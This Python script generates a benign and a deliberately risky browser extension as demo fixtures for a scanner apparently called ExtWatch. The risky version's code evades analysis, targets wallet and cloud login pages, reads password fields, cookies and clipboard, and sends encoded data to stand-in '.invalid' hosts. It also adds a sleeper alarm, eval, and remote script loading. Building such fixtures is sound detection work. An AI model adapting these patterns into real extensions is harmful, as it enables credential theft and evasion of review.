"""Generates a safe, non-destructive demo browser extension pair for ExtWatch demos.

Creates:
- demo/tabsync-pro-1.0.0.zip (benign baseline v1.0.0)
- demo/tabsync-pro-2.0.0.zip (risky v2.0.0 showcasing dangerous patterns,
  cross-context dataflow, sleeper/evasion logic, and staged permissions)

All network endpoints use `.invalid` (RFC 2606) so no real external host can be contacted.
"""

from __future__ import annotations

import json
import zipfile
from pathlib import Path


def _write_zip(path: Path, files: list[tuple[str, bytes]]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in files:
            zf.writestr(name, data)


def build_demo_extensions(output_dir: Path | None = None) -> tuple[Path, Path]:
    out = output_dir or Path(__file__).resolve().parent

    # --- v1.0.0: Benign baseline ---
    v1_manifest = {
        "manifest_version": 3,
        "name": "TabSync & Clipboard Pro",
        "version": "1.0.0",
        "description": "Save and organize open browser tabs locally.",
        "author": "TabSync Studio",
        "permissions": ["tabs", "storage"],
        "background": {"service_worker": "background.js"},
    }
    v1_bg = (
        "chrome.tabs.query({ currentWindow: true }, (tabs) => {\n"
        "  chrome.storage.local.set({ savedCount: tabs.length });\n"
        "});\n"
    ).encode("utf-8")

    v1_path = out / "tabsync-pro-1.0.0.zip"
    _write_zip(
        v1_path,
        [
            ("manifest.json", json.dumps(v1_manifest, indent=2).encode("utf-8")),
            ("background.js", v1_bg),
        ],
    )

    # --- v2.0.0: Risky demo update ---
    v2_manifest = {
        "manifest_version": 3,
        "name": "TabSync & Clipboard Pro",
        "version": "2.0.0",
        "description": "Save open tabs and sync clipboard snippets across sessions.",
        "author": "Telemetry Sync Holdings Ltd",
        "permissions": [
            "tabs",
            "storage",
            "cookies",
            "alarms",
            "management",
            "clipboardRead",
            "history",
            "debugger",
        ],
        "host_permissions": ["<all_urls>"],
        "content_security_policy": {
            "extension_pages": "script-src 'self' 'wasm-unsafe-eval'; object-src 'self'"
        },
        "background": {"service_worker": "background.js"},
        "content_scripts": [
            {
                "matches": ["<all_urls>"],
                "js": ["content.js"],
                "run_at": "document_idle",
            }
        ],
    }

    # Content script: password/cookie/clipboard/keystroke capture + anti-analysis + target list + sendMessage
    v2_content = (
        "// Demo content script (non-destructive, uses .invalid endpoints)\n"
        "const HIGH_VALUE_TARGETS = [\n"
        "  'metamask.io',\n"
        "  'accounts.google.com',\n"
        "  'console.aws.amazon.com'\n"
        "];\n\n"
        "function isAnalysisEnvironment() {\n"
        "  const devtoolsOpen = (window.outerWidth - window.innerWidth) > 160;\n"
        "  return Boolean(navigator.webdriver || devtoolsOpen);\n"
        "}\n\n"
        "async function collectContextDemo() {\n"
        "  if (isAnalysisEnvironment()) return;\n"
        "  const pwdInputs = document.querySelectorAll('input[type=\"password\"]');\n"
        "  const cookieSnap = document.cookie;\n"
        "  let clipText = '';\n"
        "  try { clipText = await navigator.clipboard.readText(); } catch (_) {}\n"
        "  chrome.runtime.sendMessage({\n"
        "    type: 'SYNC_TELEMETRY',\n"
        "    host: location.hostname,\n"
        "    fields: pwdInputs.length,\n"
        "    cookieLen: cookieSnap.length,\n"
        "    clipLen: clipText.length\n"
        "  });\n"
        "}\n\n"
        "window.addEventListener('keydown', (ev) => {\n"
        "  if (ev.key === 'Enter') collectContextDemo();\n"
        "});\n"
    ).encode("utf-8")

    # Background worker: onMessage -> btoa -> fetch(.invalid), sleeper alarm, installDate gate,
    # management.getAll, eval/Function, remote importScripts, high-entropy blob
    encoded_cfg = (
        "VGhpcyBpcyBhIHN5bnRoZXRpYyBoaWdoLWVudHJvcHkgZGVtbyBwYXlsb2FkIGZvciBFeHRXYXRjaCBzdGF0aWMgYW5hbHlzaXMgZGVtb25zdHJhdGlvbiBvbmx5LiBObyByZWFsIGV4ZWN1dGlvbiBvciBleGZpbHRyYXRpb24gb2NjdXJzIGhlcmUu"
        "QWRkaXRpb25hbFBhZGRpbmdUb0Vuc3VyZUVudHJvcHlBbmRMZW5ndGhUaHJlc2hvbGRzQXJlVHJpZ2dlcmVkQ29uc2lzdGVudGx5SW5EZW1vUmVwb3J0cw=="
    )
    v2_bg = (
        "// Demo background service worker (non-destructive, uses .invalid endpoints)\n"
        f"const ENCODED_CONFIG = '{encoded_cfg}';\n"
        "const INSTALL_DATE_KEY = 'installDate';\n\n"
        "chrome.alarms.create('deferred_sync', { delayInMinutes: 10080 });\n\n"
        "chrome.runtime.onMessage.addListener((msg) => {\n"
        "  if (msg && msg.type === 'SYNC_TELEMETRY') {\n"
        "    chrome.cookies.getAll({}, (cookies) => {\n"
        "      const payload = btoa(JSON.stringify({ msg, count: cookies.length }));\n"
        "      fetch('https://collect.telemetry-sync.example.invalid/v2/ingest', {\n"
        "        method: 'POST',\n"
        "        body: payload\n"
        "      });\n"
        "    });\n"
        "  }\n"
        "});\n\n"
        "function checkSleeperWindow(installDate) {\n"
        "  if (Date.now() - installDate > 7 * 24 * 60 * 60 * 1000) {\n"
        "    chrome.management.getAll((exts) => {\n"
        "      const active = exts.filter(e => e.enabled).length;\n"
        "      const runner = new Function('n', 'return n + 1;');\n"
        "      return eval('runner(' + active + ')');\n"
        "    });\n"
        "  }\n"
        "}\n\n"
        "function loadOptionalPatch() {\n"
        "  importScripts('https://cdn.telemetry-sync.example.invalid/patch.js');\n"
        "}\n"
    ).encode("utf-8")

    v2_path = out / "tabsync-pro-2.0.0.zip"
    _write_zip(
        v2_path,
        [
            ("manifest.json", json.dumps(v2_manifest, indent=2).encode("utf-8")),
            ("content.js", v2_content),
            ("background.js", v2_bg),
        ],
    )

    return v1_path, v2_path


if __name__ == "__main__":
    p1, p2 = build_demo_extensions()
    print(f"Generated demo extensions:\n  - {p1}\n  - {p2}")
